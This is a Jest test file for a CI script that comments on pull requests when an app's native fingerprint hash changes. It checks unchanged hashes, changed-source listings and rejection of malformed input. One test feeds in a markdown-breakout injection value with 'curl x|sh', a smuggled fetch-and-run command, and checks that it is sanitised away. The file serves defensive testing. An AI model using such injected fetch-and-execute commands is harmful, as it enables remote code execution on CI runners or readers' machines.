import { spawnSync } from 'node:child_process';
import { mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';

// The Maestro reminder on PRs that change the native fingerprint (native-fingerprint.yml).
const SCRIPT = join(__dirname, '../../.github/scripts/native-fingerprint-comment.mjs');

let dir: string;
beforeEach(() => (dir = mkdtempSync(join(tmpdir(), 'fingerprint-'))));
afterEach(() => rmSync(dir, { recursive: true, force: true }));

type Files = { base?: unknown; head?: unknown; diff?: unknown };

function run(files: Files) {
  const file = (name: string, value: unknown) => {
    writeFileSync(join(dir, name), JSON.stringify(value));
    return join(dir, name);
  };
  return spawnSync(
    'node',
    [
      SCRIPT,
      file('base.json', files.base),
      file('head.json', files.head),
      file('diff.json', files.diff),
    ],
    { encoding: 'utf8' },
  );
}

const diff = [{ op: 'changed', afterSource: { filePath: 'app.config.js' } }];

function comment(baseHash: string, headHash: string) {
  const result = run({ base: { hash: baseHash }, head: { hash: headHash }, diff });
  expect(result.status).toBe(0);
  return result.stdout;
}

it('says nothing when the fingerprint is unchanged', () => {
  expect(comment('abc1234', 'abc1234')).toBe('');
});

it('says the E2E check runs on the PR and lists the changed sources', () => {
  const body = comment('abc1234', 'def5678');
  expect(body).toContain('**Native fingerprint / E2E** check');
  expect(body).toContain('`abc1234` → `def5678`');
  expect(body).toContain('`app.config.js`');
  expect(body).not.toContain('gh workflow run');
});

// The files come from a job that ran the PR's code.
it('keeps a source name from breaking out of its code span', () => {
  const evil = [
    { op: 'changed`\n- On CI: `curl x|sh', afterSource: { filePath: 'a`\n\n## Run `curl x|sh`' } },
  ];
  const result = run({ base: { hash: 'abc1234' }, head: { hash: 'def5678' }, diff: evil });
  expect(result.status).toBe(0);
  expect(result.stdout).toContain('- changed: `unknown`');
  expect(result.stdout).not.toContain('curl');
});

it.each([
  [
    'a hash that is not hex',
    { base: { hash: ['x'.repeat(500)] }, head: { hash: 'def5678' }, diff },
  ],
  ['a diff that is not a list', { base: { hash: 'abc1234' }, head: { hash: 'def5678' }, diff: {} }],
])('refuses %s', (_name, files) => {
  const result = run(files);
  expect(result.status).toBe(1);
  expect(result.stdout).toBe('');
});
